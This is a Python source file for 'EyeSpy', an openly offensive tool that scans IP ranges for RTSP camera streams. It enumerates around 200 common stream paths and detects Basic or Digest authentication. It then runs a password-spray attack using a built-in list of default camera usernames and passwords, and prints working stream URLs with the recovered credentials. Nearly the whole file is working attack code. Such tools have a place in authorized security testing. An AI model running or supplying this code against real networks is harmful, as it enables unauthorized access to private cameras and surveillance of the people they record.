#!/usr/bin/env python3
"""
EyeSpy - RTSP Discovery and Credential Testing Tool
Converted from PowerShell to Python for Linux compatibility
Original by: Miiden
"""

import socket
import hashlib
import base64
import re
import sys
import argparse
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import List, Tuple, Optional, Dict
from dataclasses import dataclass

# Global timeout
TIMEOUT = 200

# RTSP ports to scan
RTSP_PORTS = [554, 8554, 5554]

# RTSP paths to test
RTSP_PATHS = [
    "", "0/1", "0/video1", "1", "axis-media/media.amp", "cam/realmonitor", "Streaming/Channels/101",
    "1.AMP", "1/h264major", "1/main", "1/stream1", "1080p", "11", "12", "125", "1440p", "480p", "4K", "666",
    "720p", "access_code", "access_name_for_stream_1_to_5", "api/mjpegvideo.cgi", "av0_0", "av2", "avc", "avn=2",
    "AVStream1_1", "axis-media/media.amp?camera=1", "axis-media/media.amp?videocodec=h264", "cam",
    "cam/realmonitor?channel=0&subtype=0", "cam/realmonitor?channel=1&subtype=0", "cam/realmonitor?channel=1&subtype=1",
    "cam/realmonitor?channel=1&subtype=1&unicast=true&proto=Onvif", "CAM_ID.password.mp2", "cam0", "cam0_0", "cam0_1",
    "cam1", "cam1/h264", "cam1/h264/multicast", "cam1/mjpeg", "cam1/mpeg4", "cam1/mpeg4?user='username'&pwd='password'",
    "cam1/onvif-h264", "camera.stm", "ch0", "ch0_0.h264", "ch0_unicast_firststream", "ch0_unicast_secondstream",
    "ch00/0", "ch001.sdp", "CH001.sdp", "ch01.264", "ch01.264?", "ch01.264?ptype=tcp", "ch1/0", "ch1_0", "ch1-s1",
    "ch2/0", "ch2_0", "ch3/0", "ch3_0", "ch4/0", "ch4_0", "channel1", "GetData.cgi", "gnz_media/main", "h264",
    "h264.sdp", "h264/ch1/sub/av_stream", "h264/media.amp", "h264_stream", "h264_vga.sdp", "h264Preview_01_main",
    "h264Preview_01_sub", "HD", "HighResolutionVideo", "image.mpg", "img/media.sav", "img/media.sav?channel=1",
    "img/video.asf", "img/video.sav", "ioImage/1", "ipcam.sdp", "ipcam_h264.sdp", "ipcam_mjpeg.sdp", "live",
    "live.sdp", "live/av0", "live/ch0", "live/ch00_0", "live/ch01_0", "live/ch01_0", "live/h264", "live/main",
    "live/main0", "live/mpeg4", "live_mpeg4.sdp", "live_st1", "live1.sdp", "live3.sdp", "livestream",
    "LowResolutionVideo", "main", "media", "media.amp", "media.amp?streamprofile=Profile1", "media/media.amp",
    "media/video1", "MediaInput/h264", "MediaInput/mpeg4", "medias2", "mjpeg/media.smp", "mp4", "mpeg/media.amp",
    "mpeg4", "mpeg4/1/media.amp", "mpeg4/media.amp", "mpeg4/media.smp", "mpeg4unicast", "mpg4/rtsp.amp",
    "multicaststream", "now.mp4", "nph-h264.cgi", "nphMpeg4/g726-640x", "nphMpeg4/g726-640x48", "nphMpeg4/g726-640x480",
    "nphMpeg4/nil-320x240", "ONVIF/MediaInput", "onvif1", "onvif-media/media.amp", "play1.sdp", "play2.sdp",
    "profile1/media.smp", "profile2/media.smp", "profile5/media.smp", "rtpvideo1.sdp", "rtsp_live0", "rtsp_live1",
    "rtsp_live2", "rtsp_tunnel", "rtsph264", "rtsph2641080p", "snap.jpg", "StdCh1", "stream", "stream.sdp", "stream/0",
    "stream/1", "stream/live.sdp", "stream1", "streaming/channels/0", "streaming/channels/1", "Streaming/Channels/1",
    "Streaming/Unicast/channels/101", "tcp/av0_0", "test", "tmpfs/auto.jpg", "trackID=1",
    "ucast/11", "udpstream", "user.pin.mp2", "v2", "video", "video.3gp", "video.h264", "video.mjpg", "video.mp4",
    "video.pro1", "video.pro2", "video.pro3", "video0", "video0.sdp", "video1", "video1.sdp", "VideoInput/1/h264/1",
    "VideoInput/1/mpeg4/1", "videoinput_1/h264_1/media.stm", "videoMain", "videostream.asf", "vis", "wfov"
]

# Auth test paths
AUTH_TEST_PATHS = ["TWlpZGVu", "axis-media/media.amp", "cam/realmonitor", "Streaming/Channels/101"]

# Credential lists
USER_LIST = ["Admin", "admin", "admin1", "administrator", "Administrator",
             "aiphone", "root", "Root", "service", "supervisor", "ubnt"]

PASS_LIST = ["", "0000", "00000", "1111", "111111", "1111111",
             "123", "1234", "12345", "123456", "1234567", "12345678",
             "123456789", "12345678910", "4321", "666666", "6fJjMKYx",
             "888888", "9999", "admin", "admin pass", "Admin", "admin123",
             "administrator", "Administrator", "aiphone", "camera",
             "Camera", "fliradmin", "GRwvcj8j", "hikvision", "hikadmin",
             "HuaWei123", "ikwd", "jvc", "kj3TqCWv", "meinsm", "pass",
             "Pass", "password", "password123", "qwerty", "qwerty123",
             "Recorder", "reolink", "root", "service", "supervisor",
             "support", "system", "tlJwpbo6", "toor", "tp-link", "ubnt",
             "user", "wbox", "wbox123", "Y5eIMz3C","dpro12345"]


@dataclass
class OpenPort:
    ip_address: str
    port: int
    status: str = "Open"
    auth_type: Optional[str] = None


@dataclass
class AuthPath:
    ip_address: str
    port: int
    path: str
    auth_type: str


def print_banner():
    """Print the EyeSpy banner"""
    banner = """
=========================================================
                
=========================================================
         _______             _______             
        |    ___.--.--.-----|     __.-----.--.--.
        |    ___|  |  |  -__|__     |  _  |  |  |
        |_______|___  |_____|_______|   __|___  |
                |_____|             |__|  |_____|   
                                
=========================================================
                By: Miiden
=========================================================
    """
    print(banner)


def print_help():
    """Print help message"""
    help_text = """
========================================================================================================
               
========================================================================================================
                                 _______             _______             
                                |    ___.--.--.-----|     __.-----.--.--.
                                |    ___|  |  |  -__|__     |  _  |  |  |
                                |_______|___  |_____|_______|   __|___  |
                                        |_____|             |__|  |_____|   
                                
========================================================================================================
                                By: Miiden
========================================================================================================
 
Check GitHub for more detailed descriptions.

General Usage Parameters:
+======================================================================================================+
|     Parameter     |   Value    |                  Description                                        |
+===================+============+=====================================================================+
|      --search     | IP(/Range) | Scans the provided IP/Range for Open RTSP Ports.                    |
|      --noauth     | IP(/Range) | Checks the provided IP/Range if authentication is required.         |
|       --auto      | IP(/Range) | All of the above automatically.                                     |
+===================+============+=====================================================================+
|    --authattack   | IP:Port    | Performs a Password spray attack on provided targets.               |
|       --path      | 'Path'     | Requires --authattack, Set a Known Path to Attack                    |
+======================================================================================================+

Optional Parameters:
+======================================================================================================+
|     Parameter     |   Value    |                  Description                                        |
+===================+============+=====================================================================+
| --timeout         | (10-2000)  | (Default: 200) Set Global Receive Timeout Value.                    |
| --help            |    N/A     | Shows this Help.                                                    |
+======================================================================================================+

Example Usage:

# Search for common open RTSP ports on a single IP or across a range.
  python eyespy.py --search 192.168.0.1/24

# Searches for common open RTSP ports and checks common paths if authentication is required.
  python eyespy.py --noauth 192.168.0.123
 
# Performs a password spraying attack with common credentials on a known open IP:Port
  python eyespy.py --authattack 192.168.0.13:8554

# Performs a password spraying attack with common credentials on a known open IP:Port/Path
  python eyespy.py --authattack 192.168.0.200:554 --path 'MyStream'

# Performs all of the above automatically across a single IP or Range
  python eyespy.py --auto 192.168.0.1/24

# Shows this help message
  python eyespy.py --help

========================================================================================================
"""
    print(help_text)


def get_ip_range(target: str) -> List[str]:
    """
    Convert IP or CIDR range to list of IPs
    Matches PowerShell Get-IpRange logic exactly
    """
    computers = []
    
    # Check if single IP
    single_ip_pattern = r'^((25[0-5]|(2[0-4]|1\d|[1-9]|)\d)\.?\b){4}$'
    if re.match(single_ip_pattern, target):
        computers.append(target)
        return computers
    
    # Check if CIDR notation
    cidr_pattern = r'^((25[0-5]|(2[0-4]|1\d|[1-9]|)\d)\.?\b){4}/\b(1[6-9]|2[0-9]|3[0-2])\b$'
    if re.match(cidr_pattern, target):
        ip_part, subnet_part = target.split('/')
        subnet_bits = int(subnet_part)
        
        if subnet_bits < 16 or subnet_bits > 30:
            print(f"Warning: Enter a CIDR value between 16 and 30")
            return []
        
        octets = ip_part.split('.')
        ip_in_binary = ''
        for octet in octets:
            octet_binary = format(int(octet), '08b')
            ip_in_binary += octet_binary
        
        host_bits = 32 - subnet_bits
        network_id_binary = ip_in_binary[:subnet_bits]
        
        imax = int('1' * host_bits, 2) - 1  # -1 to remove broadcast address
        
        for i in range(1, imax + 1):
            next_host_id_decimal = i
            next_host_id_binary = format(next_host_id_decimal, f'0{host_bits}b')
            next_ip_binary = network_id_binary + next_host_id_binary
            
            ip = []
            for x in range(4):
                start_char = x * 8
                ip_octet_binary = next_ip_binary[start_char:start_char + 8]
                ip_octet_decimal = int(ip_octet_binary, 2)
                ip.append(str(ip_octet_decimal))
            
            ip_str = '.'.join(ip)
            computers.append(ip_str)
        
        return computers
    else:
        print(f"Value: [{target}] is not in a valid format")
        return []


def generate_digest(username: str, password: str, realm: str, uri: str, nonce: str) -> str:
    """
    Generate Digest authentication response
    Matches PowerShell GenerateDigest logic exactly
    """
    # MD5(username:realm:password)
    user_realm_pass = f"{username}:{realm}:{password}"
    user_realm_pass_hash = hashlib.md5(user_realm_pass.encode('utf-8')).hexdigest()
    
    # MD5(method:uri)
    method_uri = f"DESCRIBE:{uri}"
    method_uri_hash = hashlib.md5(method_uri.encode('utf-8')).hexdigest()
    
    # MD5(MD5(username:realm:password):nonce:MD5(method:uri))
    response_string = f"{user_realm_pass_hash}:{nonce}:{method_uri_hash}"
    response_hash = hashlib.md5(response_string.encode('utf-8')).hexdigest()
    
    return response_hash


def scan_port(ip: str, port: int) -> Optional[OpenPort]:
    """Scan a single port on an IP"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(0.1)
        result = sock.connect_ex((ip, port))
        sock.close()
        
        if result == 0:
            return OpenPort(ip_address=ip, port=port)
    except:
        pass
    return None


def get_open_rtsp_ports(ip_addresses: List[str]) -> List[OpenPort]:
    """Scan IPs for open RTSP ports"""
    print("Checking for IPs with Open RTSP Ports:\n")
    
    open_ports = []
    
    def scan_ip_ports(ip):
        results = []
        for port in RTSP_PORTS:
            result = scan_port(ip, port)
            if result:
                results.append(result)
        return results
    
    # Use ThreadPoolExecutor for parallel scanning
    with ThreadPoolExecutor(max_workers=min(len(ip_addresses) * len(RTSP_PORTS), 50)) as executor:
        futures = {executor.submit(scan_ip_ports, ip): ip for ip in ip_addresses}
        
        for future in as_completed(futures):
            try:
                results = future.result()
                open_ports.extend(results)
            except Exception as e:
                pass
    
    if len(open_ports) == 0:
        print("[-] No Open RTSP Ports detected.\n")
        return []
    
    print("\n[+] Valid IPs With Open Ports Discovered.\n")
    print("=========================================================")
    
    for result in open_ports:
        print(f"[+] Open: {result.ip_address}:{result.port}")
    
    return open_ports


def get_auth_type(open_ports: List[OpenPort]) -> List[OpenPort]:
    """Detect authentication type for open ports"""
    print("\nChecking for Auth Types:\n")
    
    found_auth = []
    
    for open_port in open_ports:
        ip = open_port.ip_address
        port = open_port.port
        auth_detected = False
        unknown_auth = False
        
        for test_path in AUTH_TEST_PATHS:
            if auth_detected:
                break
            
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(TIMEOUT / 1000.0)
                sock.connect((ip, port))
                
                request = f"DESCRIBE rtsp://{ip}:{port}/{test_path} RTSP/1.0\r\n"
                request += "CSeq: 1\r\n\r\n"
                
                sock.sendall(request.encode())
                
                response = sock.recv(4096).decode('utf-8', errors='ignore')
                sock.close()
                
                if re.search(r'(?i)\bdigest\b', response):
                    print(f"Found Digest: {ip}:{port}")
                    found_auth.append(OpenPort(ip_address=ip, port=port, auth_type="Digest"))
                    auth_detected = True
                    break
                elif re.search(r'(?i)\bbasic\b', response):
                    print(f"Found Basic: {ip}:{port}")
                    found_auth.append(OpenPort(ip_address=ip, port=port, auth_type="Basic"))
                    auth_detected = True
                    break
                elif "404 Not Found" in response:
                    unknown_auth = True
            except:
                pass
        
        if not auth_detected and not unknown_auth:
            print(f"Found NoAuth: {ip}:{port}")
            found_auth.append(OpenPort(ip_address=ip, port=port, auth_type="none"))
        elif unknown_auth and not auth_detected:
            print(f"Unknown Auth: {ip}:{port}")
            found_auth.append(OpenPort(ip_address=ip, port=port, auth_type="Unknown"))
    
    print("\n[+] Found Required Auth Types\n")
    print("=========================================================\n")
    
    return found_auth


def get_valid_rtsp_paths(open_ports: List[OpenPort]) -> List[AuthPath]:
    """Find valid RTSP paths that require authentication"""
    print("\nChecking for valid RTSP Paths:\n")
    
    auth_required_paths = []
    
    for open_port in open_ports:
        ip = open_port.ip_address
        port = open_port.port
        auth_type = open_port.auth_type or "Unknown"
        valid_path_found = False
        
        for path in RTSP_PATHS:
            if valid_path_found:
                continue
            
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(TIMEOUT / 1000.0)
                sock.connect((ip, port))
                
                request = f"DESCRIBE rtsp://{ip}:{port}/{path} RTSP/1.0\r\n"
                request += "CSeq: 1\r\n\r\n"
                
                sock.sendall(request.encode())
                status_line = sock.recv(1024).decode('utf-8', errors='ignore').split('\n')[0]
                sock.close()
                
                if 'RTSP/1.0 200 OK' in status_line:
                    print(f"[+] No Auth Required: {ip}:{port}/{path}")
                    valid_path_found = True
                elif 'RTSP/1.0 401 Unauthorized' in status_line or 'RTSP/1.0 403 Forbidden' in status_line:
                    auth_required_paths.append(AuthPath(ip_address=ip, port=port, path=path, auth_type=auth_type))
            except:
                pass
    
    print("\n[+] Potential Paths Found!\n")
    print("=========================================================\n")
    
    return auth_required_paths


def generate_creds() -> List[str]:
    """Generate base64 encoded credentials"""
    auth_strings = []
    
    for user in USER_LIST:
        for passwd in PASS_LIST:
            cred_string = f"{user}:{passwd}"
            encoded = base64.b64encode(cred_string.encode('utf-8')).decode('utf-8')
            auth_strings.append(encoded)
    
    return auth_strings


def test_basic_rtsp_auth(ip: str, port: int, path: str, credential: str) -> Optional[str]:
    """Test Basic RTSP authentication"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(TIMEOUT / 1000.0)
        sock.connect((ip, port))
        
        request = f"DESCRIBE rtsp://{ip}:{port}/{path} RTSP/1.0\r\n"
        request += "CSeq: 2\r\n"
        request += f"Authorization: Basic {credential}\r\n\r\n"
        
        sock.sendall(request.encode())
        status_line = sock.recv(1024).decode('utf-8', errors='ignore').split('\n')[0]
        sock.close()
        
        if 'RTSP/1.0 200 OK' in status_line:
            decoded = base64.b64decode(credential).decode('utf-8')
            return decoded
    except socket.error:
        print(f"Warning: Connection refused by {ip}:{port} Waiting 30s before continuing.")
        time.sleep(30)
    except:
        pass
    
    return None


def test_digest_rtsp_auth(ip: str, port: int, path: str, credential: str) -> Optional[str]:
    """Test Digest RTSP authentication"""
    decoded_credentials = base64.b64decode(credential).decode('utf-8')
    username, password = decoded_credentials.split(':', 1)
    
    uri = f"rtsp://{ip}:{port}/{path}"
    
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(4 / 1000.0)  # Low timeout as per original
        sock.connect((ip, port))
        
        cseq = 1
        request = f"DESCRIBE rtsp://{ip}:{port}/{path} RTSP/1.0\r\n"
        request += f"CSeq: {cseq}\r\n\r\n"
        
        sock.sendall(request.encode())
        
        response = sock.recv(4096).decode('utf-8', errors='ignore')
        
        if re.search(r'(?i)\bdigest\b', response):
            # Extract realm and nonce
            realm_match = re.search(r'realm="([^"]+)"', response)
            nonce_match = re.search(r'nonce="([^"]+)"', response)
            
            realm = realm_match.group(1) if realm_match else ""
            nonce = nonce_match.group(1) if nonce_match else ""
            
            digest_response = generate_digest(username, password, realm, uri, nonce)
            cseq += 1
            
            request2 = f"DESCRIBE rtsp://{ip}:{port}/{path} RTSP/1.0\r\n"
            request2 += f"CSeq: {cseq}\r\n"
            request2 += f'Authorization: Digest username="{username}", password="{password}", realm="{realm}", nonce="{nonce}", uri="{uri}", response="{digest_response}"\r\n\r\n'
            
            sock.sendall(request2.encode())
            
            response2 = sock.recv(4096).decode('utf-8', errors='ignore')
            sock.close()
            
            if 'RTSP/1.0 200 OK' in response2:
                return decoded_credentials
        
        sock.close()
    except socket.error:
        print(f"Warning: Connection refused by {ip}:{port} Waiting 30s before continuing.")
        time.sleep(30)
    except:
        pass
    
    return None


def get_valid_rtsp_credential(ip: str, port: int, path: str, auth_type: str) -> Dict:
    """Try to find valid credentials"""
    credentials = generate_creds()
    total_credentials = len(credentials)
    
    for idx, cred in enumerate(credentials, 1):
        if auth_type == "Digest":
            valid_cred = test_digest_rtsp_auth(ip, port, path, cred)
        elif auth_type == "Basic":
            valid_cred = test_basic_rtsp_auth(ip, port, path, cred)
        elif auth_type == "Unknown":
            valid_cred = test_basic_rtsp_auth(ip, port, path, cred)
        else:
            valid_cred = test_basic_rtsp_auth(ip, port, path, cred)
        
        if valid_cred:
            return {"Credential": valid_cred, "CredentialFound": True}
        
        # Print progress every 100 attempts
        if idx % 100 == 0:
            print(f"Trying credential {idx}/{total_credentials}...", end='\r')
    
    return {"Credential": None, "CredentialFound": False}


def scan(targets: str):
    """Search for open RTSP ports"""
    ip_range = get_ip_range(targets)
    get_open_rtsp_ports(ip_range)
    print("\nScan completed.\n")
    print("=========================================================\n")


def noauth_scan(targets: str):
    """Scan for open ports and check paths"""
    ip_range = get_ip_range(targets)
    open_ports = get_open_rtsp_ports(ip_range)
    
    unique_ips = list(set([op.ip_address for op in open_ports]))
    
    if len(unique_ips) > 0:
        get_valid_rtsp_paths(open_ports)
    
    print("\nScan completed.\n")
    print("=========================================================\n")


def auth_attack(target: str, path: Optional[str] = None):
    """Perform password spray attack"""
    ip_and_port = target.split(':')
    if len(ip_and_port) != 2:
        print("[-] Invalid IP:Port format")
        return
    
    ip = ip_and_port[0]
    port = int(ip_and_port[1])
    
    # Check if port is open
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(0.1)
        result = sock.connect_ex((ip, port))
        sock.close()
        
        if result != 0:
            print(f"[!] Not Open: {ip}:{port}")
            return
        
        print(f"[+] Open: {ip}:{port}")
    except:
        print(f"[!] Not Open: {ip}:{port}")
        return
    
    cliaddress = [OpenPort(ip_address=ip, port=port)]
    
    if path:
        print("[?] Please note that if no credentials are found the path could be invalid.")
        print("[?] Try with --noauth or --auto next.\n")
        
        get_auth = get_auth_type(cliaddress)
        auth_required_paths = [AuthPath(ip_address=ip, port=port, path=path, auth_type=get_auth[0].auth_type if get_auth else "Unknown")]
    else:
        print("[?] Checking Connection and Paths at Target\n")
        get_auth = get_auth_type(cliaddress)
        auth_construct = [OpenPort(ip_address=ip, port=port, auth_type=get_auth[0].auth_type if get_auth else "Unknown")]
        auth_required_paths = get_valid_rtsp_paths(auth_construct)
    
    if isinstance(auth_required_paths, list) and len(auth_required_paths) > 0:
        print("=========================================================\n")
        print("Beginning Password Spray:\n")
        
        valid_credentials = []
        index = 0
        
        while index < len(auth_required_paths):
            auth_path = auth_required_paths[index]
            
            result = get_valid_rtsp_credential(auth_path.ip_address, auth_path.port, auth_path.path, auth_path.auth_type)
            
            if result["CredentialFound"]:
                valid_credentials.append({
                    "IPAddress": auth_path.ip_address,
                    "Port": auth_path.port,
                    "Path": auth_path.path,
                    "Credentials": result["Credential"]
                })
                
                print("===== Found Credentials =====")
                print(f"[+] Path: {auth_path.ip_address}:{auth_path.port}/{auth_path.path}")
                print(f"[+] Creds: {result['Credential']}\n")
                full_rtsp_string = f"rtsp://{result['Credential']}@{auth_path.ip_address}:{auth_path.port}/{auth_path.path}"
                print(f">>> {full_rtsp_string} <<<\n")
                
                # Remove current IP:Port combination
                auth_required_paths = [ap for ap in auth_required_paths 
                                      if not (ap.ip_address == auth_path.ip_address and ap.port == auth_path.port)]
            else:
                index += 1
    elif auth_required_paths is None or (isinstance(auth_required_paths, list) and len(auth_required_paths) == 0):
        print("[+] No Auth Detected, See results above.\n")
    else:
        # Single object
        print("Beginning Password Spray:\n")
        result = get_valid_rtsp_credential(auth_required_paths.ip_address, auth_required_paths.port, auth_required_paths.path, auth_required_paths.auth_type)
        
        if result["CredentialFound"]:
            print("===== Found Credentials =====")
            print(f"[+] Path: {auth_required_paths.ip_address}:{auth_required_paths.port}/{auth_required_paths.path}")
            print(f"[+] Creds: {result['Credential']}\n")
            full_rtsp_string = f"rtsp://{result['Credential']}@{auth_required_paths.ip_address}:{auth_required_paths.port}/{auth_required_paths.path}"
            print(f">>> {full_rtsp_string} <<<\n")
    
    print("Scan completed.\n")
    print("=========================================================\n")


def full_auto(targets: str):
    """Full automatic scan"""
    ip_range = get_ip_range(targets)
    open_ports = get_open_rtsp_ports(ip_range)
    
    unique_ips = list(set([op.ip_address for op in open_ports]))
    
    if len(unique_ips) > 0:
        auth_type_result = get_auth_type(open_ports)
        auth_required_paths = get_valid_rtsp_paths(auth_type_result)
        valid_credentials = []
        
        if len(auth_required_paths) > 0:
            print("Beginning Password Spray:\n")
            
            index = 0
            
            while index < len(auth_required_paths):
                auth_path = auth_required_paths[index]
                result = get_valid_rtsp_credential(auth_path.ip_address, auth_path.port, auth_path.path, auth_path.auth_type)
                
                if result["CredentialFound"]:
                    valid_credentials.append({
                        "IPAddress": auth_path.ip_address,
                        "Port": auth_path.port,
                        "Path": auth_path.path,
                        "Credentials": result["Credential"]
                    })
                    
                    print("===== Found Credentials =====")
                    print(f"[+] Path: {auth_path.ip_address}:{auth_path.port}/{auth_path.path}")
                    print(f"[+] Creds: {result['Credential']}\n")
                    full_rtsp_string = f"rtsp://{result['Credential']}@{auth_path.ip_address}:{auth_path.port}/{auth_path.path}"
                    print(f">>> {full_rtsp_string} <<<\n")
                    
                    # Remove current IP:Port combination
                    auth_required_paths = [ap for ap in auth_required_paths 
                                          if not (ap.ip_address == auth_path.ip_address and ap.port == auth_path.port)]
                    index = 0
                else:
                    index += 1
        else:
            print("=========================================================\n")
            print("No authentication required, see results above.\n")
            print("Scan completed.\n")
            print("=========================================================\n")
    
    print("\nScan completed.\n")
    print("=========================================================\n")


def main():
    parser = argparse.ArgumentParser(description='EyeSpy - RTSP Discovery Tool', add_help=False)
    parser.add_argument('--search', type=str, help='Scans the provided IP/Range for Open RTSP Ports')
    parser.add_argument('--noauth', type=str, help='Checks the provided IP/Range if authentication is required')
    parser.add_argument('--authattack', type=str, help='Performs a Password spray attack on provided targets')
    parser.add_argument('--path', type=str, help='Requires --authattack, Set a Known Path to Attack')
    parser.add_argument('--auto', type=str, help='All of the above automatically')
    parser.add_argument('--timeout', type=int, default=200, help='Set Global Receive Timeout Value (10-2000, default: 200)')
    parser.add_argument('--help', action='store_true', help='Shows help')
    
    args = parser.parse_args()
    
    global TIMEOUT
    TIMEOUT = max(10, min(2000, args.timeout))
    
    if args.help:
        print_help()
        return
    
    if not args.search and not args.auto and not args.noauth and not args.authattack:
        print("\n[!] You must Use either --search, --noauth, --authattack or --auto")
        print("[!] Run \"python eyespy.py --help\" for command line usage\n")
        return
    
    print_banner()
    print("Options:\n")
    print(f"[#] Global Receive Timeout Set To: {TIMEOUT}\n")
    print("=========================================================\n")
    
    if args.search:
        if re.match(r'^\b((25[0-5]|(2[0-4]|1\d|[1-9]|)\d)\.?\b){4}(\/\b(1[6-9]|2[0-9]|3[0-2])\b)?$', args.search):
            scan(args.search)
        else:
            print("[-] Please ensure you are entering a valid IP(/CIDR) e.g. 10.0.0.1 or 192.168.0.0/24")
    
    elif args.noauth:
        if re.match(r'^\b((25[0-5]|(2[0-4]|1\d|[1-9]|)\d)\.?\b){4}(\/\b(1[6-9]|2[0-9]|3[0-2])\b)?$', args.noauth):
            noauth_scan(args.noauth)
        else:
            print("[-] Please ensure you are entering a valid IP(/CIDR) e.g. 10.0.0.1 or 192.168.0.0/24")
    
    elif args.authattack:
        if re.match(r'^((25[0-5]|(2[0-4]|1\d|[1-9]|)\d)\.?\b){4}:\b((6553[0-5])|(655[0-2][0-9])|(65[0-4][0-9]{2})|(6[0-4][0-9]{3})|([1-5][0-9]{4})|([0-5]{0,5})|([0-9]{1,4}))\b$', args.authattack):
            auth_attack(args.authattack, args.path)
        else:
            print("[-] Please ensure you are entering a valid IP:Port combination e.g. 10.0.0.1:554")
    
    elif args.auto:
        if re.match(r'^\b((25[0-5]|(2[0-4]|1\d|[1-9]|)\d)\.?\b){4}(\/\b(1[6-9]|2[0-9]|3[0-2])\b)?$', args.auto):
            full_auto(args.auto)
        else:
            print("[-] Please ensure you are entering a valid IP(/CIDR) e.g. 10.0.0.1 or 192.168.0.0/24")


if __name__ == "__main__":
    main()

